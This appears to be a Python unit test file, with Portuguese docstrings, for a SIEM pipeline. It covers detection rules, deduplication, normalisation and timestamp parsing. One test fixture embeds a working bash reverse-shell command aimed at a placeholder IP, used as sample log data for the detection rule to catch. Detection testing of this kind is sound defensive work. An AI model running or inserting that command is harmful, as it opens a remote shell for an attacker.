"""Testes do pipeline, normalizacao e tempo (offline, sem dados reais)."""
from __future__ import annotations

import unittest
from datetime import timezone
from pathlib import Path

from orisiem.detect.engine import Engine
from orisiem.detect.rule import load_rules
from orisiem.models import parse_timestamp, severity_rank
from orisiem.normalize import normalize
from orisiem.pipeline import Pipeline
from orisiem.store import Store

RULES = Path(__file__).resolve().parents[1] / "rules"

SHELL = ('{"@timestamp":"2026-12-26T12:00:00Z",'
         '"process":{"command_line":"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"},'
         '"user":{"name":"joao"},"source":{"ip":"203.0.113.9"},'
         '"asset":{"criticality":90}}')
AUTH_FAIL = ('{"@timestamp":"2026-12-26T12:00:00Z","event":{"action":"logon",'
             '"outcome":"failure"},"user":{"name":"joao"},'
             '"source":{"ip":"203.0.113.5"}}')


def build() -> Pipeline:
    """Monta um Pipeline com as regras do repositorio e store em memoria."""
    return Pipeline(Engine(load_rules([RULES])), Store())


class TestPipeline(unittest.TestCase):
    """Fluxo parse -> detect -> score -> dedup -> caso."""

    def test_registro_vazio_vai_para_quarentena(self):
        """Registro vazio/em branco nao quebra o lote: vai para quarentena."""
        out = build().ingest("t1", ["   ", ""])
        self.assertEqual(out["received"], 2)
        self.assertEqual(out["parsed"], 0)
        self.assertEqual(len(out["quarantined"]), 2)
        self.assertEqual(out["alerts"], [])

    def test_shell_reversa_cria_alerta_e_caso(self):
        """Regra critica gera alerta com score alto e abre caso automatico."""
        out = build().ingest("t1", [SHELL])
        self.assertEqual(out["parsed"], 1)
        self.assertEqual(len(out["alerts"]), 1)
        alert = out["alerts"][0]
        self.assertEqual(alert["rule_id"], "proc-shell-reversa-001")
        self.assertGreaterEqual(alert["score"], 70)
        self.assertEqual(alert["band"], "high")
        self.assertEqual(len(out["cases"]), 1)

    def test_deduplicacao_no_pipeline(self):
        """O mesmo evento no mesmo bucket de tempo nao gera alerta repetido."""
        pipeline = build()
        first = pipeline.ingest("t1", [SHELL])
        second = pipeline.ingest("t1", [SHELL])
        self.assertEqual(len(first["alerts"]), 1)
        self.assertEqual(second["alerts"], [])

    def test_tenant_separa_eventos(self):
        """Evento ingerido em t1 nao aparece em t2."""
        pipeline = build()
        pipeline.ingest("t1", [AUTH_FAIL])
        self.assertEqual(len(pipeline.store.events("t1")), 1)
        self.assertEqual(pipeline.store.events("t2"), [])

    def test_registro_dict_e_aceito(self):
        """Aceita dict alem de texto (serializa internamente)."""
        out = build().ingest("t1", [{"event": {"action": "logon", "outcome": "failure"},
                                      "user": {"name": "joao"}}])
        self.assertEqual(out["parsed"], 1)

    def test_correlacao_em_lote(self):
        """Cinco falhas de logon em 5 min disparam a correlacao de forca bruta."""
        records = [AUTH_FAIL.replace("12:00:00", f"12:00:{i * 10:02d}") for i in range(5)]
        out = build().ingest("t1", records)
        self.assertTrue(any(a["rule_id"] == "corr-bruteforce-001" for a in out["alerts"]))


class TestNormalize(unittest.TestCase):
    """Tabela de aliases e inferencia de acao."""

    def test_aliases(self):
        """Aliases comuns viram campos canonicos."""
        out = normalize({"src_ip": "203.0.113.5", "username": "ana", "action": "logon"})
        self.assertEqual(out["source.ip"], "203.0.113.5")
        self.assertEqual(out["user.name"], "ana")
        self.assertEqual(out["event.action"], "logon")

    def test_outcome_normalizado(self):
        """Outcome em maiuscula vira o valor canonico."""
        self.assertEqual(normalize({"outcome": "FAILED"})["event.outcome"], "failure")

    def test_inferencia_de_logon(self):
        """Mensagem de falha sem event.action infere logon/failure."""
        out = normalize({"message": "Failed password for root"})
        self.assertEqual(out["event.action"], "logon")
        self.assertEqual(out["event.outcome"], "failure")


class TestTempo(unittest.TestCase):
    """parse_timestamp e severity_rank."""

    def test_epoch_ms(self):
        """Epoch em milissegundos e reconhecido e convertido em UTC."""
        ts = parse_timestamp(1790000000000)
        self.assertEqual(ts.tzinfo, timezone.utc)
        self.assertEqual(ts.year, 2026)

    def test_iso(self):
        """ISO-8601 com Z."""
        self.assertEqual(parse_timestamp("2026-12-26T12:00:00Z").year, 2026)

    def test_invalido_usa_agora(self):
        """Texto invalido cai para o instante atual."""
        self.assertEqual(parse_timestamp("nao e data").year, 2026)

    def test_severity_rank(self):
        """Ranking de severidade e desconhecida vale low."""
        self.assertEqual(severity_rank("critical"), 4)
        self.assertEqual(severity_rank("desconhecida"), 1)


if __name__ == "__main__":
    unittest.main()
